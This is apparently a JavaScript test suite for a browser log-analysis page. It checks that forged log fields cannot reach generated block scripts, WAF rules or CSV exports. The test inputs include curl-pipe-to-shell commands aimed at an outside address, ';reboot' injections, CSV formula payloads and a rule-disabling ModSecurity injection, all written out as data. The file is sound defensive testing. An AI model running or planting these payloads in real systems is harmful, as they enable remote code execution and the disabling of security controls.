// Logs are written by whoever is knocking: user agents, URLs, headers and quoted request data are theirs to choose.
// These tests feed the page lines made to mislead it, and check that nothing but real addresses reaches the
// things it writes (block scripts, drafted rules, CSV), and that one bad line never ends a load.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import { fileURLToPath } from 'node:url';
import { openPage } from './helpers.js';

const UFW = (src, extra = '') => `Nov  7 10:00:01 web kernel: [UFW BLOCK] IN=eth0 OUT= SRC=${src} DST=192.0.2.10 LEN=60 TTL=50 PROTO=TCP SPT=40000 DPT=22 SYN${extra}`;
const native = (id, src, headers, body = []) => [
  `--${id}-A--`, `[07/Nov/2026:10:00:00.000000 +0000] Yx${id} ${src} 50000 192.0.2.10 80`,
  `--${id}-B--`, 'POST /login HTTP/1.1', 'Host: example.com', ...headers,
  ...(body.length ? [`--${id}-C--`, ...body] : []),
  `--${id}-F--`, 'HTTP/1.1 200 OK',
  `--${id}-H--`, 'Message: Warning. [id "942100"] [msg "SQL Injection Attack Detected via libinjection"] [severity "CRITICAL"] [tag "attack-sqli"]',
  `--${id}-Z--`, ''];

test('only real addresses count as addresses', async () => {
  const p = openPage(), ok = x => p.g(`!!ipBits(${JSON.stringify(x)})`);
  for (const good of ['203.0.113.5', '::1', '::', '2001:db8::1', '2001:db8:0:0:0:0:0:1', 'FE80::1', '::ffff:203.0.113.5', '64:ff9b::192.0.2.1']) assert.ok(ok(good), good);
  for (const bad of ['::;curl -s http://203.0.113.66/x|sh;', '$(reboot)::', "::'", '1:2:3:4:5:6:7:8::9', '1::2::3', 'g::1', '12345::1', '1:2:3:4:5:6:7::8',
    '1:2:3', '203.0.113.5;reboot', '203.0.113', '203.0.113.256', '1.2.3.4.5', '::ffff:203.0.113', '=HYPERLINK("x")::', ' ', '']) assert.ok(!ok(bad), bad);
  // an IPv4 address written as IPv6 keeps all four of its numbers
  assert.notEqual(p.g('ipBits("::ffff:203.0.113.5")'), p.g('ipBits("::ffff:203.9.9.9")'));
  assert.equal(p.g('ipBits("::ffff:203.0.113.5")'), p.g('ipBits("::ffff:cb00:7105")'));
  await p.done();
});

test('a forwarded-for header that is not an address never becomes a source, or a line in a block script', async () => {
  const p = openPage();
  const evil = '::;curl -s http://203.0.113.66/x|sh;';
  const lines = [];
  for (let k = 0; k < 30; k++) lines.push(...native(`aaaa${1000 + k}`, '192.168.1.5', [`X-Forwarded-For: ${evil}`]));
  lines.push(...native('bbbb0001', '192.168.1.5', ['X-Forwarded-For: 203.0.113.80']));
  lines.push(...native('bbbb0002', '192.168.1.5', ['X-Forwarded-For: 1:2:3:4:5:6:7:8::9'])); // used to throw and end the load
  lines.push(...native('bbbb0003', '192.168.1.5', ['X-Forwarded-For: ::ffff:203.0.113.81']));
  await p.load('modsec_audit.log', lines.join('\n'));
  assert.deepEqual(p.errors, []);
  const srcs = new Set(p.rows().map(r => r.src));
  assert.equal(p.rows().length, 33, 'every request is still read');
  assert.deepEqual([...srcs].sort(), ['192.168.1.5', '203.0.113.80', '203.0.113.81']); // the proxy's own address when the header is no good
  for (const fmt of ['ufw', 'ipset', 'nft', 'opnalias', 'opnapi', 'win', 'cloudflare', 'modsec']) {
    const out = p.w.eval(`blockScripts(${JSON.stringify(['203.0.113.80', evil, '198.51.100.0/24', '2001:db8::/32', '203.0.113.5/99', "1.2.3.4' ; reboot", '203.0.113.9/24/1'])}, ${JSON.stringify(fmt)})`);
    const text = out.text + out.undo;
    assert.ok(text.includes('203.0.113.80') && text.includes('198.51.100.0/24') && text.includes('2001:db8::/32'), fmt);
    for (const no of ['curl -s http', 'reboot', '/99', '/24/1']) assert.ok(!text.includes(no), `${fmt}: ${no}`);
  }
  await p.done();
});

test('a request body cannot start a record of its own in the native audit log', async () => {
  const p = openPage();
  const body = ['a=1', '--cccc9999-A--', '[07/Nov/2026:10:00:00.000000 +0000] Yfake $(curl${IFS}203.0.113.66|sh) 1 192.0.2.10 80',
    '--cccc9999-B--', 'GET /forged HTTP/1.1', '--cccc9999-Z--'];
  await p.load('modsec_audit.log', [...native('dddd0001', '203.0.113.70', [], body), ...native('dddd0002', '203.0.113.71', [])].join('\n'));
  assert.deepEqual(p.errors, []);
  const rows = p.rows();
  assert.deepEqual(rows.map(r => r.src), ['203.0.113.70', '203.0.113.71'], 'the real record survives, the forged one does not exist');
  assert.ok(!JSON.stringify(p.g('D.uri.list')).includes('/forged'));
  await p.done();
});

test('error logs: the client is the one the server wrote, not one quoted from the request', async () => {
  const p = openPage();
  await p.load('error.log', [
    // Apache: a referer that ends in something shaped like the server's own field
    '[Sat Nov 07 10:00:00.123456 2026] [security2:error] [pid 1] [client 203.0.113.90:51000] [client 203.0.113.90] ModSecurity: Warning. Pattern match [id "913100"] [msg "scanner"] [severity "CRITICAL"] [hostname "192.0.2.10"] [uri "/"] [unique_id "AAA"], referer: http://x/[client 198.51.100.7;reboot]',
    // nginx: matched data comes before nginx's own ", client:" and can quote one; so can the referrer after it
    '2026/11/07 10:00:01 [error] 10#10: *1 [client 198.51.100.91] ModSecurity: Access denied with code 403 (phase 2). Matched Data: , client: 198.51.100.8;reboot found [id "941100"] [msg "XSS"] [severity "2"] [unique_id "BBB"], client: 198.51.100.91, server: example.com, request: "GET /?q=1 HTTP/1.1", host: "example.com", referrer: "http://x/, client: 192.0.2.99, server: y"',
    // nginx without the connector's own field: the last ", client: x, server:" that parses is used, and it has to be an address
    '2026/11/07 10:00:02 [error] 10#10: *2 ModSecurity: Access denied with code 403 (phase 2). Matched Data: , client: 198.51.100.8;reboot, server: z found [id "941100"] [msg "XSS"] [severity "2"] [unique_id "CCC"], client: 198.51.100.92, server: example.com, request: "GET / HTTP/1.1", host: "example.com"',
  ].join('\n'));
  assert.deepEqual(p.errors, []);
  assert.deepEqual(p.rows().map(r => r.src), ['203.0.113.90', '198.51.100.91', '198.51.100.92']);
  await p.done();
});

test('one line that trips a parser is skipped, and the rest of the file still loads', async () => {
  const p = openPage();
  await p.load('mixed.log', [
    JSON.stringify({ action: 'block', src: 5, dst: {}, __timestamp__: 7, interface: [] }),   // fields of the wrong kind
    JSON.stringify({ timestamp: '2026-11-07T10:00:00.000000+0000', event_type: 'alert', src_ip: 5, alert: 'x' }),
    '#Fields:' + ' '.repeat(40000) + 'x' + ' '.repeat(40000),                                  // used to take seconds to read
    UFW('203.0.113.5'),
  ].join('\n'));
  assert.deepEqual(p.errors, []);
  assert.ok(p.rows().some(r => r.src === '203.0.113.5'), 'the good line after the bad ones is there');
  await p.done();
});

test('an IPv4 address written as IPv6 is the same source, and private ones stay private', async () => {
  const p = openPage();
  await p.load('ufw.log', [UFW('::ffff:203.0.113.5'), UFW('203.0.113.5', ' URGP=0'), UFW('::ffff:10.0.0.5'), UFW('not-an-address')].join('\n'));
  assert.deepEqual(p.rows().map(r => r.src), ['203.0.113.5', '203.0.113.5', '10.0.0.5', '']);
  assert.equal(p.g('ipClass("10.0.0.5") & 1'), 1);
  assert.equal(p.g('D.badIp'), 1);
  await p.done();
});

test('more than 256 methods or action labels: each event keeps its own', async () => {
  const p = openPage();
  const v3 = k => JSON.stringify({ transaction: { client_ip: '203.0.113.40', time_stamp: 'Sat Nov  7 10:00:00 2026', server_id: 'x', client_port: 1, host_ip: '192.0.2.10', host_port: 443, unique_id: 'u' + k,
    request: { method: 'M' + k, http_version: 1.1, uri: '/' + k, headers: { Host: 'example.com' } }, response: { http_code: 200, headers: {} },
    producer: { modsecurity: 'ModSecurity v3' }, messages: [{ message: 'x', details: { ruleId: '942100', severity: '2', tags: ['attack-sqli'] } }] } });
  await p.load('modsec_audit.log', Array.from({ length: 300 }, (_, k) => v3(k)).join('\n'));
  assert.deepEqual(p.errors, []);
  assert.equal(p.g('D.n'), 300);
  assert.equal(p.g('D.method.list[D.c.method[74]]'), 'M74');
  assert.equal(p.g('D.method.list[D.c.method[299]]'), 'M299');
  // dmesg -T: the timestamp is not part of the action, so 300 seconds of drops are one action, and an accept stays an accept
  const p2 = openPage();
  const dm = (sec, what) => `[Sat Nov  7 10:${String(Math.floor(sec / 60)).padStart(2, '0')}:${String(sec % 60).padStart(2, '0')} 2026] ${what}: IN=eth0 OUT= SRC=203.0.113.${sec % 250} DST=192.0.2.10 LEN=60 TTL=50 PROTO=TCP SPT=${1000 + sec} DPT=22 SYN`;
  await p2.load('dmesg.txt', [...Array.from({ length: 300 }, (_, k) => dm(k, 'nft-drop')), dm(301, 'nft-accept'),
    'Nov  7 10:00:00 web sshd[123]: Invalid user x IN= SRC=198.51.100.77 DST=192.0.2.10 PROTO=TCP SPT=1 DPT=22'].join('\n'));
  assert.deepEqual(p2.errors, []);
  const rows = p2.rows();
  assert.deepEqual([...new Set(rows.map(r => r.act))].sort(), ['NFT-ACCEPT', 'NFT-DROP']);
  assert.equal(rows.find(r => r.act === 'NFT-ACCEPT').group, 2);
  assert.ok(!rows.some(r => r.src === '198.51.100.77'), 'a line sshd wrote is not a packet');
  await p.done(); await p2.done();
});

test('timestamps with a date but no zone follow the timezone setting', async () => {
  const p = openPage(); // ?tz=UTC
  await p.load('fw.log', '2026-11-07 10:00:00 fw kernel: [UFW BLOCK] IN=eth0 OUT= SRC=203.0.113.5 DST=192.0.2.10 LEN=60 PROTO=TCP SPT=1 DPT=22\n' +
    '2026-11-07T10:00:01+02:00 fw kernel: [UFW BLOCK] IN=eth0 OUT= SRC=203.0.113.6 DST=192.0.2.10 LEN=60 PROTO=TCP SPT=1 DPT=22');
  const rows = p.rows().sort((a, b) => a.src.localeCompare(b.src));
  assert.equal(rows[0].ts, Date.UTC(2026, 10, 7, 10, 0, 0));
  assert.equal(rows[1].ts, Date.UTC(2026, 10, 7, 8, 0, 1)); // a written offset still wins
  const z = openPage({ url: 'http://localhost/?tz=Asia/Tokyo' });
  await z.load('fw.log', '2026-11-07 10:00:00 fw kernel: [UFW BLOCK] IN=eth0 OUT= SRC=203.0.113.5 DST=192.0.2.10 LEN=60 PROTO=TCP SPT=1 DPT=22');
  assert.equal(z.rows()[0].ts, Date.UTC(2026, 10, 7, 1, 0, 0));
  await p.done(); await z.done();
});

test('CSV cells cannot be read as formulas', async () => {
  const p = openPage(), cell = x => p.g(`csvCell(${JSON.stringify(x)})`);
  assert.equal(cell('=HYPERLINK("http://203.0.113.66/"&A1)'), '"\'=HYPERLINK(""http://203.0.113.66/""&A1)"');
  assert.equal(cell("=cmd|'/C calc'!A0"), "'=cmd|'/C calc'!A0");
  assert.equal(cell('+1+1'), "'+1+1"); assert.equal(cell('@SUM(A1)'), "'@SUM(A1)"); assert.equal(cell('-x'), "'-x");
  assert.equal(cell('-1'), '-1'); assert.equal(cell('443'), '443'); assert.equal(cell('203.0.113.5'), '203.0.113.5'); assert.equal(cell('a,b'), '"a,b"');
  await p.done();
});

test('drafted exclusions leave out a path that could close the rule\'s quotes', async () => {
  const p = openPage();
  const item = scope => ({ rule: '920350', kind: 'path', scope, hits: 30, legit: 30, uLegit: 30, uOther: 0, verdict: 'clean', srcs: new Set() });
  p.w.eval(`resetStore(); D.wmsg = new Map([['920350', 'Host header is a numeric IP address\\nSecRuleEngine Off']]);
    TUNE = ${JSON.stringify([item('/a" "id:1,phase:1,pass,ctl:ruleEngine=Off" x/'), item('/wp-login.php'), item('/back\\\\slash')])}.map(a => ({ ...a, srcs: new Set() }));`);
  p.w.document.querySelector('#btnTune').click();
  const text = p.w.document.querySelector('#outText').value;
  assert.ok(text.includes('"@beginsWith /wp-login.php"'));
  assert.ok(!text.includes('ruleEngine=Off') && !text.includes('slash"'), text);
  assert.equal(text.split('\n').filter(l => /^\s*SecRuleEngine/.test(l)).length, 0, 'a rule message cannot start a line of its own');
  assert.equal(text.split('\n').filter(l => /^SecRule /.test(l)).length, 1);
  await p.done();
});

test('wildcards: many stars cannot stall the page, and still match the same things', async () => {
  const p = openPage(), m = (pat, str) => p.g(`globRe(${JSON.stringify(pat)}).test(${JSON.stringify(str)})`);
  const t0 = Date.now();
  assert.equal(m('*a*a*a*a*a*a*a*a*a*a*b', 'a'.repeat(5000)), false);
  assert.ok(Date.now() - t0 < 2000, 'took ' + (Date.now() - t0) + ' ms');
  assert.ok(m('wg*', 'WG0')); assert.ok(m('*cloud*', 'Big Cloud Co')); assert.ok(m('*.amazonaws.com', 'ec2-1.compute.amazonaws.com')); assert.ok(m('*', ''));
  assert.ok(m('/wp-*', '/wp-login.php')); assert.ok(m('a.b', 'a.b')); assert.ok(m('*sqlmap*', 'sqlmap/1.7'));
  assert.ok(!m('a.b', 'axb')); assert.ok(!m('wg*', 'eth0')); assert.ok(!m('*.amazonaws.com', 'amazonaws.com.evil.example')); assert.ok(!m('a*', 'ba'));
  await p.done();
});

test('the page may only talk to itself and the two DNS services', async () => {
  const page = readFileSync(fileURLToPath(new URL('../index.html', import.meta.url)), 'utf8');
  const csp = /<meta http-equiv="Content-Security-Policy" content="([^"]+)">/.exec(page)[1];
  assert.match(csp, /default-src 'none'/);
  assert.match(csp, /connect-src 'self' https:\/\/cloudflare-dns\.com https:\/\/dns\.google(;|$)/);
  assert.ok(!/https?:\/\/(?!cloudflare-dns\.com|dns\.google)/.test(csp), 'no other host is allowed');
  const p = openPage();
  assert.match(p.g('RDNS_PROVIDERS.google.url("5.113.0.203.in-addr.arpa", "PTR")'), /edns_client_subnet=0\.0\.0\.0\/0/); // keeps the viewer's network from the name servers asked
  await p.done();
});
